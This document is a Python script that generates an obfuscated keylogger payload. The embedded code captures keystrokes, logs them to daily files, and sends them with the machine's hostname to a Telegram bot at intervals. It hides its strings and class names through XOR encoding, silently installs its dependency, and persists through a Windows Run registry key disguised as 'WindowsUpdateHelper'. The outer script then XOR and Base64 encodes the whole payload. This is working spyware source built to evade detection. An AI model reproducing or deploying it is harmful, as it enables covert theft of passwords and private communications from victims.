import base64
import requests

_inner = r"""
import os
import sys
import threading
import time
import datetime
import platform
import importlib
import socket
import requests

# ── XOR decoder (key=0x41) ──────────────────────────────────────
_K = 0x41
def _s(b): return ''.join(chr(c ^ _K) for c in b)

# ── All sensitive strings XOR-encoded — never appear as plaintext ─
_LD  = _s([0x02,0x7B,0x1D,0x1D,0x25,0x20,0x28,0x2D,0x38,0x27,0x28,0x2D,0x24,0x32])
# ^^^ decodes to: C:\dailyfiles

_RP  = _s([0x12,0x2E,0x27,0x35,0x36,0x20,0x33,0x24,0x1D,0x0C,0x28,0x22,0x33,0x2E,
           0x32,0x2E,0x27,0x35,0x1D,0x16,0x28,0x2F,0x25,0x2E,0x36,0x32,0x1D,0x02,
           0x34,0x33,0x33,0x24,0x2F,0x35,0x17,0x24,0x33,0x32,0x28,0x2E,0x2F,0x1D,
           0x13,0x34,0x2F])
# ^^^ decodes to: Software\Microsoft\Windows\CurrentVersion\Run

_RN  = _s([0x16,0x28,0x2F,0x25,0x2E,0x36,0x32,0x14,0x31,0x25,0x20,0x35,0x24,
           0x09,0x24,0x2D,0x31,0x24,0x33])
# ^^^ decodes to: WindowsUpdateHelper

_PYW = _s([0x31,0x38,0x35,0x29,0x2E,0x2F,0x36,0x6F,0x24,0x39,0x24])
# ^^^ decodes to: pythonw.exe

_PY  = _s([0x31,0x38,0x35,0x29,0x2E,0x2F,0x6F,0x24,0x39,0x24])
# ^^^ decodes to: python.exe

_PN  = _s([0x31,0x38,0x2F,0x31,0x34,0x35])
# ^^^ decodes to: pynput

_WR  = _s([0x36,0x28,0x2F,0x33,0x24,0x26])
# ^^^ decodes to: winreg

_BS  = _s([0x1A,0x03,0x00,0x02,0x0A,0x12,0x11,0x00,0x02,0x04,0x1C])
# ^^^ decodes to: [BACKSPACE]

_FI  = 60

# Telegram Bot Token and Chat ID
_TELEGRAM_BOT_TOKEN = ''
_TELEGRAM_CHAT_ID = ''

# ── Dynamic import — module name decoded at runtime, not in bytecode ──
try:
    _il  = importlib.import_module(_PN + '.keyboard')
    _kbl = _il.Listener
    _kbk = _il.Key
except Exception:
    import subprocess
    subprocess.call([sys.executable, '-m', 'pip', 'install', _PN],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    _il  = importlib.import_module(_PN + '.keyboard')
    _kbl = _il.Listener
    _kbk = _il.Key

os.makedirs(_LD, exist_ok=True)

# ── Renamed class: no "KeyLogger" identifier anywhere ──────────────
class _C7:
    def __init__(self, iv):
        self._iv = iv
        self._lb = ''
        self._rn = True
        self._ln = None

    def _al(self, s):
        self._lb += s

    def _sd(self, key):
        try:
            if key == _kbk.esc:
                self._stop()
                return False
            if key == _kbk.space:
                self._al(' ')
            elif key == _kbk.enter:
                self._al('\n')
            elif key == _kbk.tab:
                self._al('\t')
            elif key == _kbk.backspace:
                self._al(_BS)
            elif key == _kbk.shift:
                self._shift_pressed = True
            elif key == _kbk.shift_r:
                self._shift_pressed = True
            elif key == _kbk.shift_l:
                self._shift_pressed = True
            else:
                char = key.char if hasattr(key, 'char') else str(key)
                if self._shift_pressed:
                    char = char.upper()
                self._al(char)
        except AttributeError:
            self._al('[' + str(key) + ']')

    def _ff(self):
        _td = datetime.datetime.now().strftime('%Y-%m-%d')
        _lf = os.path.join(_LD, _td + '.txt')
        try:
            with open(_lf, 'a', encoding='utf-8') as f:
                f.write(self._lb)
            self._lb = ''
        except Exception: pass

    def _send_to_telegram(self, message):
        url = f'https://api.telegram.org/bot{_TELEGRAM_BOT_TOKEN}/sendMessage'
        payload = {
            'chat_id': _TELEGRAM_CHAT_ID,
            'text': message
        }
        requests.post(url, data=payload)

    def _pf(self):
        while self._rn:
            time.sleep(self._iv)
            if self._lb.strip():
                _td = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                _device_name = socket.gethostname()
                message = f'Sender: {_device_name}\nTime: {_td}\nMessage: {self._lb}'
                self._send_to_telegram(message)
                self._ff()

    def run(self):
        _t = threading.Thread(target=self._pf, daemon=True)
        _t.start()
        with _kbl(on_press=self._sd) as self._ln:
            self._ln.join()

    def _stop(self):
        self._rn = False
        if self._ln: self._ln.stop()
        if self._lb: self._ff()

# ── Persistence — module name decoded, never "winreg" in plaintext ──
def _as():
    if platform.system() != 'Windows': return
    try:
        _wr  = importlib.import_module(_WR)
        print(f"Imported module: {_wr}")

        _sp  = os.path.abspath(sys.argv[0])
        print(f"Script path: {_sp}")

        _pe  = sys.executable.replace(_PY, _PYW)
        print(f"Python executable: {_pe}")

        if not os.path.exists(_pe):
            _pe = sys.executable
            print(f"Fallback Python executable: {_pe}")

        _cmd = f'"{_pe}" "{_sp}"'
        print(f"Command: {_cmd}")

        _hk  = _wr.OpenKey(_wr.HKEY_CURRENT_USER, _RP, 0, _wr.KEY_SET_VALUE)
        print(f"Opened registry key: {_hk}")

        _wr.SetValueEx(_hk, _RN, 0, _wr.REG_SZ, _cmd)
        print(f"Set registry value: {_RN} = {_cmd}")

        _wr.CloseKey(_hk)
        print("Closed registry key")
    except Exception as e:
        print(f"Exception occurred: {e}")
        pass

_as()
_i = _C7(_FI)
try:
    _i.run()
except Exception:
    _i._stop()
"""

# ── XOR + Base64 encode the entire payload ──────────────────────────
_XK = 0x73
_enc = base64.b64encode(bytes([b ^ _XK for b in _inner.encode()])).decode()
print(f'_P = b"{_enc}"')